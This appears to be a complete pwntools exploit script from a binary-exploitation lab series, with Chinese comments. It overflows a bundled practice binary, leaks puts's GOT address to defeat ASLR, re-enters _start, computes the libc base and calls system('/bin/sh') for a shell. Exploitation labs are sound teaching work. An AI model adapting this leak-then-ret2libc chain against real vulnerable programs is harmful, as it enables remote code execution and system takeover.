#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CLS-06 ret2libc3 利用脚本（ASLR 全开，泄露 + 二次触发）
=========================================================
第一轮：ret2puts 泄露 GOT 表中 puts 的真实地址，并返回 _start 让程序重新执行；
第二轮：用本机配套 libc 的符号偏移反推基址，再调 system("/bin/sh")。

libc 基址 = 泄露的 puts 运行地址 - libc 文件内 puts 符号偏移
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent.parent / "common"))
import pwnkit                                        # noqa: E402
from pwn import p32, u32, log                        # noqa: E402

HERE = Path(__file__).resolve().parent
BINARY = str(HERE / "ret2libc3")
LIBC = str(HERE.parent.parent / "common" / "libc" / "libc.so.6")


def main() -> int:
    elf = pwnkit.setup(BINARY)
    libc = pwnkit.ELF(LIBC)
    pwnkit.assert_offset(BINARY, pwnkit.CANONICAL_OFFSET)

    puts_plt = elf.plt["puts"]
    puts_got = elf.got["puts"]
    start_addr = elf.symbols["_start"]
    log.info(f"puts@plt = {puts_plt:#x}, puts@GOT = {puts_got:#x}, "
             f"_start = {start_addr:#x}")

    io = pwnkit.start(BINARY)
    io.recvline()                       # banner

    # ---------- 第一轮：puts(puts_got) 泄露，然后回 _start ----------
    payload1 = b"A" * pwnkit.CANONICAL_OFFSET
    payload1 += p32(puts_plt)
    payload1 += p32(start_addr)         # puts 返回后重新进入程序
    payload1 += p32(puts_got)           # puts 的参数
    io.sendline(payload1)

    leak_line = io.recvline()
    leak_bytes = leak_line[:4]
    puts_runtime = u32(leak_bytes.ljust(4, b"\x00"))
    log.info(f"puts 运行时真实地址 = {puts_runtime:#x}")

    # ---------- 基于配套 libc 计算基址与目标符号 ----------
    libc_base = puts_runtime - libc.symbols["puts"]
    assert libc_base & 0xFFF == 0, f"libc 基址未页对齐: {libc_base:#x}"
    system_addr = libc_base + libc.symbols["system"]
    binsh_addr = libc_base + next(libc.search(b"/bin/sh\x00"))
    log.info(f"libc 基址 = {libc_base:#x}")
    log.info(f"system   = {system_addr:#x}")
    log.info(f'"/bin/sh" = {binsh_addr:#x}')

    # ---------- 第二轮：程序已重入，再次溢出调 system ----------
    io.recvline()                       # 重入后的 banner
    payload2 = b"A" * pwnkit.CANONICAL_OFFSET
    payload2 += p32(system_addr)
    payload2 += p32(0xDEADBEEF)
    payload2 += p32(binsh_addr)
    io.sendline(payload2)

    ok, data = pwnkit.check_shell(io)
    output = (f"[leak] puts={puts_runtime:#x} libc_base={libc_base:#x} "
              f"system={system_addr:#x} binsh={binsh_addr:#x}\n"
              + data.decode("utf-8", "replace"))
    print(output)
    pwnkit.save_evidence(__file__, f"run_{pwnkit.stamp()}.log", output)

    if ok:
        log.success("ret2libc3 泄露 GOT 绕过 ASLR 成功拿 shell")
        return 0
    log.failure("ret2libc3 利用失败")
    return 1


if __name__ == "__main__":
    sys.exit(main())
